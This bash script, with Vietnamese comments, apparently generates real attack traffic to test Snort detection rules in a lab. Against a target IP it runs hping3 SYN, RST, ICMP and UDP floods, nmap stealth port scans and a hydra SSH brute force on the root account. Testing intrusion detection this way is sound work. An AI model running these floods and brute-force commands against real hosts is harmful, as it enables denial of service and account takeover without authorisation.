#!/usr/bin/env bash
# Sinh traffic tấn công THẬT để demo (chạy trên MÁY HACKER .139).
# Gồm: SYN/ICMP/UDP/RST flood -> quét cổng (SYN/FIN/XMAS/NULL) -> SSH brute force.
# Cần cài: sudo apt-get install -y hping3 nmap hydra
# Dùng:    sudo ./test_attacks.sh <target-ip> [count]   (mặc định: 192.168.189.161)
set -uo pipefail

TARGET="${1:-192.168.189.161}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLIST="$SCRIPT_DIR/wordlists/small.txt"

command -v hping3 >/dev/null || { echo "Thiếu hping3: sudo apt-get install -y hping3"; exit 1; }
command -v nmap   >/dev/null || { echo "Thiếu nmap: sudo apt-get install -y nmap"; exit 1; }

# Flood trong 5 giây (KHÔNG dùng -c để chắc chắn vượt ngưỡng detection_filter;
# timeout để tránh treo). hping3 --flood gửi hàng chục nghìn gói/giây.
flood() { timeout 5 sudo hping3 "$@" --flood "$TARGET" || true; }

echo "== Target: $TARGET =="

echo "[1/5] DDoS: SYN flood"
flood -S -p 80
echo "[2/5] DDoS: RST flood"
flood -R -p 80
echo "[3/5] DDoS: ICMP flood"
flood --icmp
echo "[4/5] DDoS: UDP flood"
flood --udp -p 53

echo "[5/5] Quét cổng: SYN / FIN / XMAS / NULL"
sudo nmap -sS -p 1-1024 "$TARGET" || true
sudo nmap -sF -p 1-1024 "$TARGET" || true
sudo nmap -sX -p 1-1024 "$TARGET" || true
sudo nmap -sN -p 1-1024 "$TARGET" || true

echo "[+] Brute force: SSH (hydra)"
if command -v hydra >/dev/null; then
    if [ -f "$WORDLIST" ]; then
        sudo hydra -t 4 -l root -P "$WORDLIST" "ssh://$TARGET" || true
    else
        echo "    (không thấy wordlist $WORDLIST, bỏ qua)"
    fi
else
    echo "    (chưa có hydra: sudo apt-get install -y hydra, bỏ qua brute force)"
fi

echo
echo "Ghi chú: các rule FTP/HTTP/Telnet/RDP cần Victim có dịch vụ tương ứng mới bắt được"
echo "(vd chạy hydra -P $WORDLIST ftp://$TARGET khi Victim mở FTP)."
echo "Xong. Trên IDS xem: /var/log/snort/alert_fast.txt và Elasticsearch."
